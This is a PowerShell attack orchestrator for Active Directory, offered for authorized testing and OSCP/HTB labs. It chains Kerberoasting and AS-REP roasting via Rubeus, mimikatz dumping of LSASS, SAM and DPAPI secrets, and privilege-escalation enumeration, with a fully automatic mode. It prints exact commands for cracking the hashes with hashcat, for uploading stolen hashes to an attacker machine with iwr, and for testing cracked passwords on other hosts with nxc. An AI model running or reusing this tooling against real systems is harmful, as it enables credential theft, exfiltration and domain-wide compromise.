<#
    markad.ps1  --  one-stop AD attack wizard: numbered menu, Full Auto chain, "what's next"
    Orchestrates markroast (Kerberoasting + AS-REP roasting), markkatz
    (LSASS/SAM/DPAPI via mimikatz), and markpeas-win (local privesc) behind a
    single numbered menu -- pick [1] Full Auto to chain everything, or run
    any step on its own. Tracks what's been run, cracked, and dumped across
    the session and suggests the next move each time the menu redraws,
    instead of you re-deriving it from scattered output.

        Authorized security testing / OSCP / HTB lab use only.

    Usage:
        powershell -ep bypass -f markad.ps1                       # numbered menu
        powershell -ep bypass -f markad.ps1 -Wizard                # force the menu even if auto-detected non-interactive
        powershell -ep bypass -f markad.ps1 -Auto -Wordlist rockyou.txt   # Full Auto chain, no menu, no prompts
        powershell -ep bypass -f markad.ps1 -RubeusPath C:\Tools\Rubeus.exe -MimikatzPath C:\Tools\mimikatz\x64\mimikatz.exe
        powershell -ep bypass -f markad.ps1 -Man                   # print the manual commands, run nothing

    Expects markroast.ps1, markkatz.ps1, and markpeas-win.ps1 either next to
    this script, or at the sibling toolkit layout ..\markroast\markroast.ps1,
    ..\markkatz\markkatz.ps1, ..\markpeas-win\markpeas-win.ps1. Override with
    -RoastScript / -KatzScript / -PeasScript if they live elsewhere.
    markpeas-win is optional -- markad still runs fully without it, just
    tells you it's missing when [5]/Full Auto would have offered it.

    Note: PowerShell flags use a single dash (-Wizard, -Man), not double-dash
    (--wizard, --man) like Linux CLI tools -- a double-dash flag is silently
    ignored rather than erroring, which looks like it did nothing.
#>

[CmdletBinding()]
param(
    [string]$RubeusPath = "",
    [string]$MimikatzPath = "",
    [string]$RoastScript = "",
    [string]$KatzScript = "",
    [string]$PeasScript = "",
    [switch]$Auto,
    [switch]$Wizard,
    [switch]$Man,
    [switch]$NoColor,
    [string]$Wordlist,
    [string]$UploadUrl,
    [string]$OutDir = "."
)

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

# ------------------------------------------------------------------ colour ----
function _c($t, $col) {
    if ($NoColor) { return $t }
    $map = @{ red=31; yel=33; grn=32; cyn=36; mag=35; wht=37; dim=90 }
    "$([char]27)[1;$($map[$col])m$t$([char]27)[0m"
}
function RED($t){_c $t 'red'}; function YEL($t){_c $t 'yel'}; function GRN($t){_c $t 'grn'}
function CYN($t){_c $t 'cyn'}; function MAG($t){_c $t 'mag'}; function DIM($t){_c $t 'dim'}
function Section($t) {
    Write-Host ""
    Write-Host (MAG ("##### " + $t + " " + ("#" * [Math]::Max(2, 55 - $t.Length))))
}
function Step($t) {
    Write-Host ""
    Write-Host (CYN "== $t ==")
}

$Interactive = (-not $Auto) -and ([Environment]::UserInteractive) -and (-not [Console]::IsInputRedirected)
function Confirm($prompt, $defaultYes = $true) {
    if (-not $Interactive) { return $defaultYes }
    $suffix = if ($defaultYes) { "[Y/n]" } else { "[y/N]" }
    $ans = Read-Host "  $prompt $suffix"
    if (-not $ans) { return $defaultYes }
    return $ans -match '^[Yy]'
}

# ---------------------------------------------------------- resolve scripts ---
function Resolve-Sibling($explicit, $name, $siblingFolder) {
    if ($explicit) {
        if (Test-Path $explicit) { return $explicit }
        Write-Host (RED "  [x] -$($name)Script path given but not found: $explicit")
        return $null
    }
    $here = Join-Path $PSScriptRoot "$name.ps1"
    if (Test-Path $here) { return $here }
    $sibling = Join-Path (Split-Path -Parent $PSScriptRoot) "$siblingFolder\$name.ps1"
    if (Test-Path $sibling) { return $sibling }
    return $null
}

Write-Host (MAG "  ==== markad :: one-stop AD attack wizard ====")

$whoami = "$env:USERDOMAIN\$env:USERNAME"
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).`
    IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$inDomain = (Get-CimInstance Win32_ComputerSystem).PartOfDomain
Write-Host "  user: $whoami   elevated: $isAdmin   domain-joined: $inDomain"
if (-not $inDomain) {
    Write-Host (YEL "  [!] This machine doesn't look domain-joined -- Kerberoasting needs a domain session. Continuing anyway in case detection is wrong.")
}

$RoastScript = Resolve-Sibling $RoastScript "markroast" "markroast"
$KatzScript  = Resolve-Sibling $KatzScript  "markkatz"  "markkatz"
$PeasScript  = Resolve-Sibling $PeasScript  "markpeas-win" "markpeas-win"

if (-not $RoastScript) {
    Write-Host (RED "  [x] markroast.ps1 not found next to this script or at ..\markroast\markroast.ps1.")
    Write-Host (DIM "      Fix: drop markroast.ps1 in this same folder, or pass -RoastScript <path>.")
}
if (-not $KatzScript) {
    Write-Host (RED "  [x] markkatz.ps1 not found next to this script or at ..\markkatz\markkatz.ps1.")
    Write-Host (DIM "      Fix: drop markkatz.ps1 in this same folder, or pass -KatzScript <path>.")
}
if (-not $RoastScript -and -not $KatzScript) {
    Write-Host (RED "  [x] Neither tool is available -- nothing to run. Exiting.")
    exit 1
}

# =============================================================== -Man MODE ====
# Prints the exact literal commands the Full Auto chain would run -- nothing
# here actually executes. Useful for the exam/report, for learning the manual
# technique, or when you'd rather type each step yourself and see the raw
# tool output directly instead of markad's reformatted version.
if ($Man) {
    $rp = if ($RubeusPath) { $RubeusPath } else { "C:\Tools\Rubeus.exe" }
    $mp = if ($MimikatzPath) { $MimikatzPath } else { "C:\Tools\mimikatz\x64\mimikatz.exe" }
    $hashBase = "markroast_hashes"

    Section "Manual Playbook (copy/paste -- nothing has been run)"
    if (-not $RubeusPath -or -not $MimikatzPath) {
        Write-Host (YEL "  [i] -RubeusPath/-MimikatzPath not given -- using the common C:\Tools guess below. Adjust if yours differ.")
    }

    Write-Host ""
    Write-Host (CYN "-- Kerberoasting (any domain user, no admin needed) --")
    Write-Host "  # recon first -- no tickets requested yet"
    Write-Host "  $rp kerberoast /stats"
    Write-Host ""
    Write-Host "  # request + dump tickets for every Kerberoastable account, one line per hash"
    Write-Host "  $rp kerberoast /nowrap"
    Write-Host ""
    Write-Host (CYN "-- AS-REP roasting (no valid creds needed at all, just usernames) --")
    Write-Host "  $rp asreproast /format:hashcat /nowrap"
    Write-Host ""
    Write-Host "  # split by hash type BEFORE cracking -- hashcat needs one mode per run:"
    Write-Host "  #   `$krb5tgs`$23`$...   -> Kerberoast RC4,    mode 13100"
    Write-Host "  #   `$krb5tgs`$17`$...   -> Kerberoast AES128, mode 19600"
    Write-Host "  #   `$krb5tgs`$18`$...   -> Kerberoast AES256, mode 19700"
    Write-Host "  #   `$krb5asrep`$23`$... -> AS-REP RC4,        mode 18200"
    Write-Host "  # paste each hash type into its own file, e.g. $hashBase.m13100.txt, $hashBase.m18200.txt"
    Write-Host ""
    Write-Host (CYN "-- Transfer hashes off-target (hashcat is almost never installed on a Windows box) --")
    if ($UploadUrl) {
        Write-Host "  iwr -Method Put -InFile $hashBase.m13100.txt -Uri $UploadUrl/$hashBase.m13100.txt"
        Write-Host "  iwr -Method Put -InFile $hashBase.m19700.txt -Uri $UploadUrl/$hashBase.m19700.txt"
    } else {
        Write-Host "  iwr -Method Put -InFile $hashBase.m13100.txt -Uri http://<kali-ip>:8000/upload/$hashBase.m13100.txt"
        Write-Host (DIM "  (pass -UploadUrl to markad to have your Kali IP filled in automatically)")
    }
    Write-Host ""
    Write-Host (CYN "-- Crack on your attacker box, RC4 first (orders of magnitude faster than AES) --")
    Write-Host "  hashcat -m 13100 $hashBase.m13100.txt /usr/share/wordlists/rockyou.txt --potfile-path roast.pot --quiet"
    Write-Host "  hashcat -m 18200 $hashBase.m18200.txt /usr/share/wordlists/rockyou.txt --potfile-path asrep.pot --quiet"
    Write-Host "  hashcat -m 19700 $hashBase.m19700.txt /usr/share/wordlists/rockyou.txt --potfile-path roast_aes.pot --quiet"
    Write-Host ""
    Write-Host (CYN "-- Credential dumping -- needs local admin, run FROM an elevated prompt --")
    Write-Host "  $mp `"privilege::debug`" `"sekurlsa::logonpasswords`" `"lsadump::sam`" `"sekurlsa::dpapi`" `"exit`""
    Write-Host (DIM "  If this errors with 'Access is denied' / RtlAdjustPrivilege, you are not local admin yet.")
    Write-Host ""
    Write-Host (CYN "-- Not admin yet? Escalate or lateral-move first --")
    $pp = if ($PeasScript) { $PeasScript } else { "markpeas-win.ps1" }
    Write-Host "  whoami /priv"
    Write-Host "  powershell -ep bypass -f $pp"
    Write-Host (DIM "  ...or check whether a Kerberoast/AS-REP password you already cracked is local admin:")
    Write-Host "    nxc smb <targets> -u <user> -p '<cracked-password>'"
    Write-Host ""
    Write-Host (DIM "  markad -Man done. Nothing was executed.")
    exit 0
}

# ================================================================== STATE =====
$roastJson = Join-Path $OutDir "markad_roast.json"
$asrepJson = Join-Path $OutDir "markad_asrep.json"
$katzJson  = Join-Path $OutDir "markad_katz.json"
$script:crackedAccounts = @()
$script:uncrackedByMode = @{}
$script:katzHits = 0
$script:ran = @{ roast = $false; asrep = $false; creds = $false; peas = $false }

# Shared by both the Kerberoast and AS-REP roast passes -- reads markroast's
# JSON back and folds cracked/uncracked accounts into the script-scoped
# tracking so the menu, suggestions, and final summary see both roast types
# together regardless of which order they were run in.
function Merge-RoastResult($jsonPath) {
    if (-not (Test-Path $jsonPath)) { return }
    try {
        $result = Get-Content -Raw $jsonPath | ConvertFrom-Json
        $roastAccounts = @($result.Accounts)
        $script:crackedAccounts += @($roastAccounts | Where-Object CrackedPassword)
        $uncracked = @($roastAccounts | Where-Object { -not $_.CrackedPassword -and $_.HashcatMode })
        foreach ($mode in ($uncracked | Select-Object -ExpandProperty HashcatMode -Unique)) {
            $modeKey = "$mode"
            $file = $null
            if ($result.ModeFiles.PSObject.Properties[$modeKey]) { $file = $result.ModeFiles.$modeKey }
            $script:uncrackedByMode[$modeKey] = [pscustomobject]@{
                File  = $file
                Count = ($uncracked | Where-Object HashcatMode -eq $mode).Count
            }
        }
    } catch {
        Write-Host (YEL "  [i] Couldn't parse $jsonPath back -- continuing without that context.")
    }
}

# =============================================================== STEP FUNCS ===
function Invoke-KerberoastStep {
    if (-not $RoastScript) { return }
    Step "Kerberoasting (works as ANY domain user -- no admin needed)"
    Write-Host (DIM "  Running quiet recon first: no tickets requested yet.")

    # Hashtable splatting (@hashtable), NOT array splatting (@array): an array
    # splat to a script binds POSITIONALLY (each element fills the next
    # positional parameter in order), it does not parse "-Flag value" pairs
    # the way typing them on a command line does. Only @hashtable maps
    # key/value pairs onto named parameters. Confirmed by smoke test: an
    # array splat silently misaligned every argument after the first two.
    $roastCommon = @{}
    if ($RubeusPath) { $roastCommon.RubeusPath = $RubeusPath }
    if ($NoColor)    { $roastCommon.NoColor = $true }
    if ($UploadUrl)  { $roastCommon.UploadUrl = $UploadUrl }

    try {
        & $RoastScript @roastCommon -Scope stats -Auto
        $statsExit = $LASTEXITCODE
    } catch {
        Write-Host (RED "  [x] markroast -Scope stats threw an error: $($_.Exception.Message)")
        Write-Host (DIM "      Try running it directly to see the full error: powershell -ep bypass -f `"$RoastScript`" -Scope stats")
        $statsExit = 1
    }

    if ($statsExit -ne 0) {
        Write-Host (YEL "  [!] Stats pass failed or found nothing -- check the Rubeus path/output above.")
        Write-Host (DIM "      No SPN accounts doesn't mean no Kerberoasting path: also try [3] AS-REP roasting.")
        return
    }
    if (Confirm "Proceed to request + crack tickets for all Kerberoastable accounts?") {
        $script:ran.roast = $true
        $roastFull = $roastCommon.Clone()
        $roastFull.Scope = "all"
        $roastFull.Json = $roastJson
        if ($Wordlist) { $roastFull.Wordlist = $Wordlist }
        try {
            & $RoastScript @roastFull -Auto
        } catch {
            Write-Host (RED "  [x] markroast -Scope all threw an error: $($_.Exception.Message)")
        }
        Merge-RoastResult $roastJson
    } else {
        Write-Host (DIM "  Skipped full roast. Re-run any time: powershell -ep bypass -f `"$RoastScript`" -Scope all -Wordlist <wordlist>")
    }
}

function Invoke-AsrepStep {
    if (-not $RoastScript) { return }
    Step "AS-REP roasting (no valid creds needed at all, just usernames)"
    $roastCommon = @{}
    if ($RubeusPath) { $roastCommon.RubeusPath = $RubeusPath }
    if ($NoColor)    { $roastCommon.NoColor = $true }
    if ($UploadUrl)  { $roastCommon.UploadUrl = $UploadUrl }

    if (Confirm "Try AS-REP roasting now?") {
        $script:ran.asrep = $true
        $asrepArgs = $roastCommon.Clone()
        $asrepArgs.Scope = "asrep"
        $asrepArgs.Json = $asrepJson
        if ($Wordlist) { $asrepArgs.Wordlist = $Wordlist }
        try {
            & $RoastScript @asrepArgs -Auto
        } catch {
            Write-Host (RED "  [x] markroast -Scope asrep threw an error: $($_.Exception.Message)")
        }
        Merge-RoastResult $asrepJson
    } else {
        Write-Host (DIM "  Skipped AS-REP roast. Re-run any time: powershell -ep bypass -f `"$RoastScript`" -Scope asrep -Wordlist <wordlist>")
    }
}

function Invoke-CredsStep {
    if (-not $KatzScript) { return }
    Step "Credential dumping -- LSASS / SAM / DPAPI (needs local admin)"

    if (-not $isAdmin) {
        Write-Host (YEL "  [!] Not elevated -- mimikatz's sekurlsa/lsadump need SeDebugPrivilege as local admin, so skipping markkatz for now.")
        Write-Host ""
        if ($script:crackedAccounts.Count -gt 0) {
            Write-Host (GRN "  Good news: you already have $($script:crackedAccounts.Count) cracked password(s) from roasting. Use them:")
            foreach ($a in $script:crackedAccounts) {
                Write-Host "    * $($a.SamAccountName) : $($a.CrackedPassword)"
                Write-Host "      $(DIM "-> check if this account is local admin here: nxc smb 127.0.0.1 -u $($a.SamAccountName) -p '$($a.CrackedPassword)' --local-auth")"
                Write-Host "      $(DIM "-> or on other hosts: nxc smb <targets> -u $($a.SamAccountName) -p '$($a.CrackedPassword)'")"
            }
            Write-Host ""
            Write-Host (DIM "  If one of those turns out to be local admin, re-run this wizard from an elevated prompt as that user")
            Write-Host (DIM "  (runas /user:$env:USERDOMAIN\<user> powershell, or a fresh RDP session), and this step will run for real.")
        } else {
            Write-Host (DIM "  No cracked creds yet either. Try [2]/[3] roasting first, or [5] local privesc.")
        }
        return
    }

    $script:ran.creds = $true
    $katzSplat = @{ Module = "all"; Json = $katzJson }
    if ($MimikatzPath) { $katzSplat.MimikatzPath = $MimikatzPath }
    if ($NoColor)      { $katzSplat.NoColor = $true }
    if ($UploadUrl)    { $katzSplat.UploadUrl = $UploadUrl }
    if ($Wordlist)     { $katzSplat.Wordlist = $Wordlist }
    try {
        & $KatzScript @katzSplat -Auto
    } catch {
        Write-Host (RED "  [x] markkatz threw an error: $($_.Exception.Message)")
        Write-Host (DIM "      Try running it directly to see the full error: powershell -ep bypass -f `"$KatzScript`" -Wizard")
    }
    if (Test-Path $katzJson) {
        try {
            $katzResult = Get-Content -Raw $katzJson | ConvertFrom-Json
            $script:katzHits = @($katzResult.lsass | Where-Object { $_.NTLM -or $_.Cleartext }).Count +
                        @($katzResult.sam).Count + @($katzResult.dpapi).Count
        } catch {
            Write-Host (YEL "  [i] Couldn't parse $katzJson back -- see markkatz's own output above for results.")
        }
    }
}

function Invoke-PrivescStep {
    Step "Local privilege escalation enumeration (markpeas-win)"
    if ($isAdmin) {
        Write-Host (DIM "  Already elevated -- skipping local privesc enumeration.")
        return
    }
    if (-not $PeasScript) {
        Write-Host (YEL "  [i] markpeas-win.ps1 not found next to this script or at ..\markpeas-win\markpeas-win.ps1.")
        Write-Host (DIM "      Pass -PeasScript <path> if you have it, or fetch it separately.")
        return
    }
    if (Confirm "Run markpeas-win.ps1 now for local privesc enumeration?") {
        $script:ran.peas = $true
        try {
            $peasSplat = @{}
            if ($NoColor) { $peasSplat.NoColor = $true }
            & $PeasScript @peasSplat
        } catch {
            Write-Host (RED "  [x] markpeas-win threw an error: $($_.Exception.Message)")
            Write-Host (DIM "      Try running it directly: powershell -ep bypass -f `"$PeasScript`"")
        }
    } else {
        Write-Host (DIM "  Skipped. Re-run any time: powershell -ep bypass -f `"$PeasScript`"")
    }
}

# ============================================================ FINAL SUMMARY ===
function Show-Summary {
    Section "markad Summary"
    if ($script:ran.roast -or $script:ran.asrep) {
        Write-Host "  Roasting      : $($script:crackedAccounts.Count) password(s) cracked (Kerberoast + AS-REP combined)"
    } else {
        Write-Host "  Roasting      : not run yet"
    }
    if ($script:ran.creds) {
        Write-Host "  Cred dumping  : $($script:katzHits) item(s) recovered"
    } elseif (-not $isAdmin) {
        Write-Host "  Cred dumping  : skipped (not elevated)"
    } else {
        Write-Host "  Cred dumping  : not run"
    }
    Write-Host "  Local privesc : $(if ($script:ran.peas) { 'ran' } elseif ($isAdmin) { 'skipped (already elevated)' } else { 'not run' })"

    if ($script:uncrackedByMode.Count -gt 0) {
        Write-Host ""
        Write-Host (YEL "  Uncracked hashes -- exact next commands:")
        foreach ($modeKey in $script:uncrackedByMode.Keys) {
            $entry = $script:uncrackedByMode[$modeKey]
            if ($entry.File) {
                if ($UploadUrl) {
                    Write-Host "    $(DIM "-> iwr -Method Put -InFile $($entry.File) -Uri $UploadUrl/$($entry.File)")"
                } else {
                    Write-Host "    $(DIM "-> transfer $($entry.File) off-target, then: hashcat -m $modeKey $($entry.File) <wordlist>")"
                }
            }
        }
    }

    Write-Host ""
    if ($script:crackedAccounts.Count -eq 0 -and $script:katzHits -eq 0) {
        Write-Host (DIM "  Nothing usable recovered this pass. If roasting ran without -Wordlist,")
        Write-Host (DIM "  re-run with -Wordlist <path> to actually crack what was found.")
    } else {
        Write-Host (GRN "  You have usable credentials -- loot them into your report before moving laterally.")
    }
    Write-Host ""
    Write-Host (DIM "  markad done.")
}

# ============================================================== SUGGESTIONS ===
# Simplified relative of LFIRecon's wizard suggestion engine: one line, most
# useful action first, based on what's actually happened this session.
function Get-Suggestion {
    if (-not $script:ran.roast) { return "[2] Kerberoast first -- free info, no admin needed" }
    if (-not $script:ran.asrep) { return "[3] AS-REP roast -- cheap complementary check, no creds needed at all" }
    if ($script:crackedAccounts.Count -gt 0 -and -not $isAdmin) {
        return "test your cracked creds for local admin (nxc smb <target> -u <user> -p '<pass>'), or try [5] Local privesc"
    }
    if ($isAdmin -and -not $script:ran.creds) { return "[4] Credential dump -- you're admin, pull LSASS/SAM/DPAPI now" }
    if (-not $isAdmin -and -not $script:ran.peas) { return "[5] Local privesc -- nothing cracked yet, enumerate for an escalation path" }
    if ($script:uncrackedByMode.Count -gt 0) { return "crack the uncracked hashes off-target -- see [0] summary for exact commands" }
    return "all steps done -- [0] for the final summary"
}

# =================================================================== MENU =====
function Show-Menu {
    Write-Host ""
    Write-Host (MAG "  ==== markad :: main menu ====")
    $m1 = ""
    $m2 = if ($script:ran.roast) { GRN " [done]" } else { "" }
    $m3 = if ($script:ran.asrep) { GRN " [done]" } else { "" }
    $m4 = if ($script:ran.creds) { GRN " [done]" } elseif (-not $isAdmin) { DIM " [needs admin]" } else { "" }
    $m5 = if ($script:ran.peas)  { GRN " [done]" } elseif ($isAdmin) { DIM " [not needed, already admin]" } else { "" }
    Write-Host "    [1] Full Auto        - Kerberoast -> AS-REP -> creds (if admin) -> privesc, chained$m1"
    Write-Host "    [2] Kerberoast only  - SPN accounts, any domain user$m2"
    Write-Host "    [3] AS-REP roast     - DontRequirePreauth, no creds needed at all$m3"
    Write-Host "    [4] Credential dump  - LSASS/SAM/DPAPI via mimikatz, needs local admin$m4"
    Write-Host "    [5] Local privesc    - markpeas-win.ps1 enumeration$m5"
    Write-Host "    [0] Summary + exit"
    Write-Host ""
    Write-Host (YEL "  Suggested next: $(Get-Suggestion)")
}

function Invoke-FullAuto {
    Invoke-KerberoastStep
    Invoke-AsrepStep
    Invoke-CredsStep
    Invoke-PrivescStep
}

# ==================================================================== MAIN ====
if (-not $Wizard -and ($Auto -or -not $Interactive)) {
    # Non-interactive: run the whole chain once, no menu, Confirm() defaults
    # to yes at every gate. This is the path already exercised live against
    # a real HTB Academy target.
    Invoke-FullAuto
    Show-Summary
} else {
    # Interactive (or -Wizard forced): numbered menu, loops until [0]/exit,
    # redrawing the ✓/needs-admin markers and suggestion each time.
    while ($true) {
        Show-Menu
        $choice = Read-Host "  select"
        $exit = $false
        switch ($choice) {
            "1" { Invoke-FullAuto }
            "2" { Invoke-KerberoastStep }
            "3" { Invoke-AsrepStep }
            "4" { Invoke-CredsStep }
            "5" { Invoke-PrivescStep }
            { $_ -in @("0", "q", "quit", "exit", "") } { $exit = $true }
            default { Write-Host (RED "  [!] invalid option -- pick 0-5") }
        }
        if ($exit) { break }
    }
    Show-Summary
}
